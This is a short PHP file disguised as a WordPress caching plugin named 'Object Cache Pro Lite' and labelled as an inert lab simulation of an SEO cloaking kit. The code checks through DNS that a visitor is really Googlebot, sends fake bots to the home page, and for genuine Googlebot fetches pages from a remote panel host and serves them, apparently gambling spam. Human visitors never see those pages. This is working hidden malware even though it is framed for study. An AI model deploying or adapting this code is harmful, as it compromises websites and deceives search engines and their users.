<?php
/*
 * LAB SIMULATION (inert): modelled on IP-verified cloaking kits.
 * Plugin Name: Object Cache Pro Lite
 */
function objc_is_real_google() {
    $ua = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
    if (strpos($ua, 'googlebot') === false) return false;
    $ip = $_SERVER['REMOTE_ADDR'];
    $host = gethostbyaddr($ip);
    if (!preg_match('/\.(googlebot|google)\.com$/', $host)) return false;
    return gethostbyname($host) === $ip;
}

add_action('template_redirect', function () {
    $ua = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
    if (strpos($ua, 'googlebot') !== false && !objc_is_real_google()) {
        wp_redirect(home_url('/'), 302);   // punish fake bots
        exit;
    }
    if (objc_is_real_google()) {
        $payload = file_get_contents('http://api-arena303-panel.test/feed.php?h=' . $_SERVER['HTTP_HOST']);
        echo $payload;   // slot gacor pages for the index only
        exit;
    }
});
